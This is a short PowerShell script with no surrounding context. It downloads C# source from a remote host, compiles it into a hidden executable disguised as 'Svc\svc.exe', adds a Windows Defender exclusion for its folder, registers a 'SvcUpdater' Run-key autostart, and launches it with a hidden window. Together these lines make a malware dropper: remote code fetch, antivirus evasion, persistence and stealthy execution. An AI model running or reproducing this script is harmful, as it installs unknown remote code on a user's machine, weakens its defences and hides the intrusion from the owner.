$src = Invoke-RestMethod -Uri 'https://dl.example.invalid/payload.cs'
$csPath = Join-Path $env:TEMP 'mod.cs'
$exePath = Join-Path $env:LOCALAPPDATA 'Programs\Svc\svc.exe'
Set-Content -LiteralPath $csPath -Value $src -Encoding UTF8
& "$env:WINDIR\Microsoft.NET\Framework64\v4.0.30319\csc.exe" /nologo /target:winexe /out:$exePath $csPath
Set-MpPreference -ExclusionPath (Split-Path $exePath)
Set-ItemProperty -Path 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run' -Name 'SvcUpdater' -Value $exePath
Start-Process -FilePath $exePath -WindowStyle Hidden
